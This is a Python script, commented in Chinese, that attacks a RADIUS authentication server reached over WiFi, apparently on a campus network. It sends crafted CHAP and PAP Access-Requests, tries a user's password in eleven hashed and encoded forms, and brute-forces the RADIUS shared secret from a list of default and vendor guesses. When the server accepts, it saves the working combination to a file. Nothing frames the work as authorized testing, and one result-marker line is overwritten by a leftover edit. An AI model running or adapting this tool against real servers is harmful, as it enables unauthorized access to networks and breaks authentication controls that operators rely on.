#!/usr/bin/env python3
"""RADIUS 密码形态探测：明文/md5/md5(md5)/sha1/base64，CHAP 与 PAP 双路"""
import socket, subprocess, re, sys, time, os, struct, hashlib, base64, json

BASE = "/root/workspace/v4"
OUT  = os.path.join(BASE, "radius6.txt")
LOG  = open(OUT, "a", encoding="utf-8")
def p(*a):
    s = " ".join(str(x) for x in a); print(s, flush=True); LOG.write(s + "\n"); LOG.flush()

P = "10.101.0.3"; GW = "172.25.0.1"
USER = "USER_ACCOUNT"; PWD = "USER_PASSWORD"

def ip_of():
    try:
        o = subprocess.run(["ip", "addr", "show", "wlan0"], capture_output=True, text=True).stdout
        m = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", o)
        return m.group(1) if m else None
    except Exception:
        return None

def set_route():
    for c in (["ip", "route", "replace", "172.25.0.0/16", "dev", "wlan0", "scope", "link", "table", "500"],
              ["ip", "route", "replace", "10.101.0.0/24", "via", GW, "dev", "wlan0", "table", "500"],
              ["ip", "route", "replace", "default", "via", GW, "dev", "wlan0", "table", "500"],
              ["ip", "rule", "del", "pref", "7900"], ["ip", "rule", "del", "pref", "7901"],
              ["ip", "rule", "add", "to", "10.101.0.3/32", "lookup", "500", "pref", "7900"],
              ["ip", "rule", "add", "to", "172.25.0.0/16", "lookup", "500", "pref", "7901"]):
        subprocess.run(c, capture_output=True)

def ready():
    if not ip_of():
        return False
    s = socket.socket(); s.settimeout(4)
    try:
        s.connect((P, 80)); return True
    except Exception:
        return False
    finally:
        s.close()

def attr(t, val):
    if len(val) > 253:
        val = val[:253]
    return struct.pack(">BB", t, len(val) + 2) + val

def pw_variants(pw):
    h1 = hashlib.md5(pw.encode()).hexdigest()
    h2 = hashlib.md5(h1.encode()).hexdigest()
    s1 = hashlib.sha1(pw.encode()).hexdigest()
    s256 = hashlib.sha256(pw.encode()).hexdigest()
    out = [
        ("plain", pw),
        ("md5-lower", h1),
        ("md5-upper", h1.upper()),
        ("md5md5", h2),
        ("sha1-hex", s1),
        ("sha1-32", s1[:32]),
        ("sha256-32", s256[:32]),
        ("md5raw-b64", base64.b64encode(hashlib.md5(pw.encode()).digest()).decode()),
        ("b64-plain", base64.b64encode(pw.encode()).decode()),
        ("plain+md5", pw + h1),
        ("md5-8", h1[:8]),
    ]
    return out

def build_chap(username, pwval, sta_ip, ident_req, chap_id=1, nas_ip="10.101.0.3"):
    ra = os.urandom(16)
    cp = bytes([chap_id]) + hashlib.md5(bytes([chap_id]) + pwval.encode() + ra).digest()
    a = attr(1, username.encode())
    a += attr(3, cp)
    a += attr(60, ra)
    a += attr(4, socket.inet_aton(nas_ip))
    a += attr(8, socket.inet_aton(sta_ip))
    a += attr(44, b"1")
    return struct.pack(">BBH", 1, ident_req, 20 + len(a)) + ra + a

def build_pap(username, pwval, sta_ip, secret, ident_req, nas_ip="10.101.0.3"):
    ra = os.urandom(16)
    pb = pwval.encode()
    if len(pb) % 16:
        pb += b"\x00" * (16 - len(pb) % 16)
    enc = b""; prev = ra
    for i in range(0, len(pb), 16):
        h = hashlib.md5(secret + prev).digest()
        blk = bytes(x ^ y for x, y in zip(pb[i:i+16], h))
        enc += blk; prev = blk
    a = attr(1, username.encode())
    a += attr(2, enc)
    a += attr(4, socket.inet_aton(nas_ip))
    a += attr(8, socket.inet_aton(sta_ip))
    a += attr(44, b"1")
    return struct.pack(">BBH", 1, ident_req, 20 + len(a)) + ra + a

def send(pkt, timeout=5):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM); s.settimeout(timeout)
    try:
        s.sendto(pkt, (P, 1812))
        d, _ = s.recvfrom(4096)
        return d
    except socket.timeout:
        return None
    except Exception as e:
        return ("ERR " + str(e)).encode()
    finally:
        s.close()

def parse(d):
    if not d or len(d) < 20 or d[:3] == b"ERR":
        return None
    code = d[0]; raw = d[20:]; attrs = []; i = 0
    while i + 2 <= len(raw):
        t = raw[i]; ln = raw[i + 1]
        if ln < 2 or i + ln > len(raw):
            break
        attrs.append((t, raw[i + 2:i + ln]))
        i += ln
    return {"code": code, "attrs": attrs}

def msg_of(r):
    if not r:
        return None
    for t, v in r["attrs"]:
        if t == 18:
            return v.decode("utf-8", "replace")
    return None

CODE = {2: "Access-Accept", 3: "Access-Reject", 11: "Access-Challenge"}

def save_ok(d, proto, variant, value):
    json.dump({"accept": True, "user": USER, "proto": proto,
               "pw_variant": variant, "pw_value": value,
               "hex": d.hex(), "ip": ip_of()},
              open(os.path.join(BASE, "RADIUS_SUCCESS.json"), "w"), indent=1)

def main():
    p("\n" + "=" * 68)
    p("radius6 密码形态探测 " + time.strftime("%H:%M:%S"))
    for _ in range(7200):
        if ready():
            break
        time.sleep(2)
    else:
        p("等WiFi超时"); return
    set_route()
    IP = ip_of()
    p("就绪 IP=" + str(IP))
    p("密码原文 = " + PWD)

    variants = pw_variants(PWD)
    p("\n密码变体 " + str(len(variants)) + " 种")

    p("\n" + "=" * 68)
    p("① CHAP（Attr-3 + Attr-60 + RequestAuth，不依赖 secret）")
    p("=" * 68)
    for name, pwval in variants:
        if not ready():
            p("网断，停"); return
        pkt = build_chap(USER, pwval, IP, ident_req=111)
        d = send(pkt); r = parse(d)
        if not r:
            p("  %-14s 无回包" % name); continue
        cn = CODE.get(r["code"], "code=%d" % r["code"])
        m = msg_of(r)
        mk = ""
        if r["code"] == 2:
            mk = "  🔴🔴🔴 ACCEPT！"
            mk = "  ★ 错误变了"
        p("  %-14s %-16s %r%s" % (name, cn, m, mk))
        if r["code"] == 2:
            p("\n★ 成功！变体=" + name + " 值=" + pwval)
            save_ok(d, "CHAP", name, pwval)
            return
        time.sleep(0.4)

    p("\n" + "=" * 68)
    p("② PAP（需要 secret，试明文与 md5 两种密码形态）")
    p("=" * 68)
    SECRETS = ["testing123", "radius", "secret", "giwifi", "sdjsxy", "123456",
               "ne", "netengine", "huawei", "h3c", "portal", "gportal",
               "giwifi123", "12345678", "88888888", "rad"]
    tried = 0
    for sec in SECRETS:
        for pname in ("plain", "md5-lower"):
            if not ready():
                p("网断，停"); return
            pwval = PWD if pname == "plain" else hashlib.md5(PWD.encode()).hexdigest()
            pkt = build_pap(USER, pwval, IP, sec.encode(), ident_req=222 + tried)
            d = send(pkt); r = parse(d)
            tried += 1
            if not r:
                p("  sec=%-12s pw=%-10s 无回包" % (sec, pname)); continue
            cn = CODE.get(r["code"], "code=%d" % r["code"])
            m = msg_of(r)
            mk = "  🔴🔴🔴 ACCEPT！" if r["code"] == 2 else ""
            if r["code"] == 2:
                p("  sec=%-12s pw=%-10s %-16s %r%s" % (sec, pname, cn, m, mk))
                p("\n★ 成功！secret=" + sec + " pw变体=" + pname)
                save_ok(d, "PAP", pname, pwval)
                return
            p("  sec=%-12s pw=%-10s %-16s %r%s" % (sec, pname, cn, m, mk))
            time.sleep(0.3)

    p("\n" + "=" * 68)
    p("③ 无 User-Password 但有 CHAP 的极简变体")
    p("=" * 68)
    for chap_id in (1, 2, 3, 0):
        if not ready():
            p("网断，停"); return
        ra = os.urandom(16)
        cp = bytes([chap_id]) + hashlib.md5(bytes([chap_id]) + PWD.encode() + ra).digest()
        a = attr(1, USER.encode()) + attr(3, cp) + attr(60, ra)
        a += attr(4, socket.inet_aton(P)) + attr(8, socket.inet_aton(IP))
        a += attr(44, b"1")
        pkt = struct.pack(">BBH", 1, 300 + chap_id, 20 + len(a)) + ra + a
        d = send(pkt); r = parse(d)
        if not r:
            p("  chap_id=%d 无回包" % chap_id); continue
        cn = CODE.get(r["code"], "code=%d" % r["code"])
        p("  chap_id=%d %-16s %r" % (chap_id, cn, msg_of(r)))
        if r["code"] == 2:
            save_ok(d, "CHAP-simple", "plain", PWD)
            return
        time.sleep(0.4)

    p("\nDONE " + time.strftime("%H:%M:%S"))

if __name__ == "__main__":
    main()
